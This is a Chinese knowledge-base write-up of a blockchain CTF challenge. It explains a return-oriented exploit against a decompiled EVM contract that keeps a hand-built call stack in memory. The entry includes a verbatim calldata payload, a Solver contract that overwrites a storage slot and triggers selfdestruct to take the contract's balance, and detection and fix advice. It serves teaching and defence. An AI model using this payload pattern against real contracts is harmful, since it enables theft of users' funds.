---
id: blockchain-solidity-evm-manual-stack-rop-memory-0x100-copydata-overwrite-set-impl-storage-die
title: EVM 手动栈机合约的 ROP：memory[0x100] 栈指针 + CALLDATACOPY 把 calldata 拷进栈区覆盖栈帧/返回地址，伪造 set_impl 调用写 storage[0x20]=自己地址，die() selfdestruct 拿款
type: scenario
domain: blockchain
path: blockchain/solidity
technique: evm-manual-stack-copydata-stack-overflow-rop-set-impl-storage-die
tags:
- blockchain
- ethereum
- evm
- solidity
- rop
- stack-overflow
- storage-write
- selfdestruct
- decompile
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1296
  verified_at: '2026-12-15T07:36:19+08:00'
  notes: 已对照原文与截图核对：手动栈机 memory[0x100] 栈指针、CALLDATACOPY(0x90000,0x44,...) + copy_data 到 0x120、set_impl storage[stack_get(0)]=stack_get(1)、die() selfdestruct、Solver 与逐字 payload 均与原文一致；已注明原文正文总长 0x184 与其逐字 payload 0x1a4 的出入；原文未标注受影响版本，未 set-versions。
url: /docs/blockchain/solidity/blockchain-solidity-evm-manual-stack-rop-memory-0x100-copydata-overwrite-set-impl-storage-die/
draft: false
kb_aliases:
- EVM ROP
- 智能合约栈溢出
- 手动栈机 ROP
- memory[0x100] 栈指针
- 合约 delegatecall 栈帧覆盖
- set_impl 任意 storage 写
- selfdestruct die
---

## 一句话结论

一个被反编译成「用 `memory[0x100]` 当栈指针的手动栈机」的合约：`0x7909947a` 先用 `CALLDATACOPY(0x90000, 0x44, len)` 把 calldata 的后半段拷到内存 0x90000，再逐字节拷到 `memory[0x120]`，而 0x120 正是该栈机的栈区——超长 calldata 覆盖栈帧的栈帧指针与返回地址后可以「EVM ROP」：把假栈帧指到 0x90140、返回地址设为 `set_impl`（0x2ea），栈上带 `(return_lbl=0x344, 自己的地址, 0x20)`，`set_impl` 执行 `storage[stack_get(0)] = stack_get(1)` 即把 `storage[0x20]`（`die` 地址）写成自己地址；随后从自己地址调 `die()`：`msg.sender == storage_20` 通过 → `selfdestruct(storage_20)` 把合约余额转给自己。

## 原理

- **合约形状（反编译）**：合约未验证，反编译器只能给出古怪伪代码（`memory[0x100]` 作为栈指针、`0x8c`/`0xb4`/`0xc3`/`get_impl`/`set_impl` 等 private 函数像 push/pop 调用）。storage[0x00] = 名字 `unknown` 的 address，storage[0x20] = `die` 的 address。selector：`0x7909947a`（栈机入口）、`set(uint256)=0x60fe47b1`、`get()=0x6d4ce63c`、`die()`（selector 0x35f46994，伪代码里条件分支调 `die()`）。
- **`get()` / `die()`**：`get()`：`require(msg.sender != storage_00); return storage_00`（完整性检查）；`die()`：`require(msg.sender == storage_20); selfdestruct(storage_20)` —— 只要把 `storage[0x20]` 写成自己地址，就能调用 `die()` 让合约 `selfdestruct` 把余额打给自己。
- **`set(uint256 value)`**：手写成栈机调用：`stack_push_frame(); stack_push(return_lbl=0x344); stack_push(value); stack_push(0x00); set_impl();`。`set_impl` 做 `storage[stack_get(0)] = stack_get(1)`（即 `storage[0x00]=value`），随后 `stack_pop()` 两次、`stack_pop_frame()`。所以只要能让 `set_impl` 以 fake 栈参数 `(0x20, 自己的地址)` 执行，就能改 `storage[0x20]`。
- **栈机实现**：`stack_push(v)`：`memory[memory[0x100]+0x20]=v; memory[0x100]+=0x20`；`stack_pop()`：`v=memory[memory[0x100]]; memory[0x100]-=0x20`；`stack_get(depth)=memory[memory[0x100]-depth*0x20]`；`stack_push_frame(){stack_push(memory[0x100])}`、`stack_pop_frame(){dest=stack_pop(); memory[0x100]=stack_pop()}` —— `memory[0x100]` 就是 SP。
- **溢出点（`0x7909947a`）**：`memory[0x100]=0x100; stack_push(0); var1=memory[0x100] /*0x120*/; stack_push(0); CALLDATACOPY(0x90000, 0x44, msg.data.length-0x44); ... stack_push_frame(); stack_push(irrelevant_lbl); stack_push(0x90000); stack_push(var1=0x120); stack_push(msg.data.length-0x44); stack_push(0); impl()`。impl 里 `copy_data()` 逐字节把 `memory[0x90000+i]` 拷到 `memory[0x120+i]`（来源基址 `stack_get(3)=0x90000`、目的 `stack_get(2)=0x120`、长度 `stack_get(0)=msg.data.length-0x44`），再 pad 到 0x40 对齐、pop×4、pop_frame。
- **为什么是栈溢出**：`memory[0x120]` 正是这个手动栈的栈区（SP 已从 0x100 逐步推进到 0x120，栈顶就在 0x120 起来），拷贝长度由攻击者 calldata 决定——超过 0x40 字节就把栈帧、`stack_pop_frame` 要恢复的 SP、以及返回地址（进入 impl 的 call/jump 目标/label）全都覆盖，从而控制 `set_impl` 的调用。
- **EVM ROP payload 构造**：把 calldata 分成 selector(0x7909947a) + 前 0x40 字节（ABI 头，被 `CALLDATACOPY` 的偏移 0x44 跳过）+ 后续字。复制到 0x120 的字依次布置：2 个字填充（覆盖既有栈内容）→ 假栈帧指针 `0x90140`（指向 payload 自己所在 0x90000+0x140）→ 返回地址 `0x2ea`（`set_impl` 的入口）→ 4 个 copy_data 自用字 `0x90000 / 0x120 / 0x140 / 0xff`（第四个必须等于此刻已复制字节数 0xff，因为在逐字节拷贝过程中它会被当作长度/计数用）→ `0x344`（`set_impl` 的 return_lbl）→ 自己的地址 → `0x20`（storage 槽）。
  `set_impl` 在伪造栈上取 `stack_get(0)=0x20`、`stack_get(1)=自己地址` → `storage[0x20] = 自己地址`；返回地址 0x344 回到 `return_lbl`。
- **收尾**：攻击合约 `Solver` 向目标 `.call(data)` 发上述 calldata，再调 `die()`（此时 `msg.sender == storage_20 = Solver 地址`，通过）→ `selfdestruct(Solver)` 把余额转给 Solver → `require(address(this).balance > 0)` → `selfdestruct(msg.sender)` 把款转给发起人。

## 触发条件

- 目标合约存在用 `memory[0x100]` 类内存指针模拟栈、且把 calldata 按用户长度拷到内存栈区的函数（手动栈机/无长度校验的 copy）。
- 存在可由栈上参数决定「写哪个 storage 槽、写什么值」的 setter（本例 `set_impl`: storage[stack_get(0)] = stack_get(1)）。
- 有一个仅要求 `msg.sender == storage[0x20]`（可控槽）的 `selfdestruct` 收尾函数。
- 合约未验证源码，需要先用 contract-library 等反编译并手工理解伪代码。

## 利用步骤

1. 反编译目标合约（contract-library 等，原文用同款在线反编译），识别 selector 分发：`set(uint256)`、`get()`、`die()`、`0x7909947a`；把 private 的 push/pop/`set_impl` 看懂。
2. 确认 storage 布局：`storage[0x00]=unknown`、`storage[0x20]=die 地址`；`die()` 条件是 `msg.sender == storage_0x20` 后 `selfdestruct(storage_20)`。
3. 在 `0x7909947a` 里找到溢出点：`CALLDATACOPY(0x90000, 0x44, msg.data.length-0x44)` + `copy_data` 把 0x90000 逐字节拷到 0x120（栈区）。
4. 按原文布局构造 calldata：selector + 0x40 字节 ABI 头 + 后面的字：2 填充字 + 假栈帧 `0x90140` + 返回地址 `0x2ea` + `0x90000` + `0x120` + `0x140` + `0xff` + `0x344` + 自己的地址 + `0x20`（原文正文写总长 0x184 / 拷贝 0x140 字节，但按其逐字 payload 实为 selector + 13 个字 = 0x1a4 字节；假栈 0x90140 对应 0x90000+0x140，以原文逐字 payload 为准）。
5. 部署 `Solver`：构造器里 `(bool result,) = address(target).call(data); require(result);` 然后 `Target(target).die(); require(address(this).balance > 0); selfdestruct(msg.sender);`。
6. `die()` 把合约资金 selfdestruct 给 Solver，Solver 再 selfdestruct 给发起人，拿款。

## PoC

原文 calldata 逐字（每条一行，按文章给出的 16 进制拼接；含 selector `7909947a` 与 13 个 32 字节字）：

```text
7909947a
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000090140
00000000000000000000000000000000000000000000000000000000000002ea
0000000000000000000000000000000000000000000000000000000000090000
0000000000000000000000000000000000000000000000000000000000000120
0000000000000000000000000000000000000000000000000000000000000140
00000000000000000000000000000000000000000000000000000000000000ff
0000000000000000000000000000000000000000000000000000000000000344
0000000000000000000000003331B3Ef4F70Ed428b7978B41DAB353Ca610D938
0000000000000000000000000000000000000000000000000000000000000020
```

```solidity
// 原文 Solver 合约
contract Target {
    function get() public returns (address);
    function set(uint a) public;
    function die() public;
}
contract Solver {
    constructor(bytes memory data) public payable {
        (bool result, ) = address(0xEfa51BC7AaFE33e6f0E4E44d19Eab7595F4Cca87).call(data);
        require(result);
        Target(0xEfa51BC7AaFE33e6f0E4E44d19Eab7595F4Cca87).die();
        require(address(this).balance > 0);
        selfdestruct(msg.sender);
    }
}
```

## 变体与关联

- 反编译与未验证合约交互方法：[[blockchain-solidity-online-decompiler-pseudocode-source-recovery]]、[[blockchain-solidity-unverified-contract-raw-calldata-interaction]]、[[blockchain-solidity-evm-disassembly-stack-reasoning-function-recovery]]。
- 同批另一题（delegatecall 沙箱 + CREATE2 黑名单绕过）：[[blockchain-solidity-delegatecall-sandbox-opcode-byte-blacklist-bypass-create2-storage-write-owner]]。
- 同「storage 槽被写 → selfdestruct/所有权」：[[blockchain-solidity-uninitialized-storage-pointer-slot0-overwrite]]、[[blockchain-solidity-array-length-underflow-arbitrary-storage-owner]]、[[blockchain-solidity-selfdestruct-force-eth-bypass-receive]]。
- 变体：calldata 字里的动态值（`0xff` 处）需按拷贝进度计算，换成别的布局要重算；栈帧指针可指回 0x90000 内任意偏移（0x90140 = 0x90000+0x140）；没被直接覆盖时也可通过 `set()` 正常入口写 storage[0]，但只能写 0 号槽。
- 边界：需要存在「手动栈 + 用户长度拷贝」这两个条件同时成立；若拷贝长度被校验 ≤0x40 或栈 SP 不落在拷贝区则链不成立；原文为 CTF 题，环境为测试链。

## 检测与防御

- 修复：对用户可控长度的内存拷贝做上限校验（`require(len <= limit)`）；不要用手写的内存指针栈模拟调用栈（改用正常 Solidity 调用）；storage 写入函数做访问控制，`selfdestruct` 的判定条件不要读取可被写成任意值的 storage 槽。
- 检测：交易 calldata 长度远大于 ABI 头且含连续零字 + 指针样值（0x90000/0x90140/0x2ea/0x344）的 32 字节字；同一合约先有大额 `selfdestruct` 且 `msg.sender` 是新建的攻击合约；合约 `storage[0x20]` 被写入非预期地址。
- 加固：升级 Solidity/用真实编译器产物避免栈机式字节码；用静态分析检查 `CALLDATACOPY` 长度是否受控。
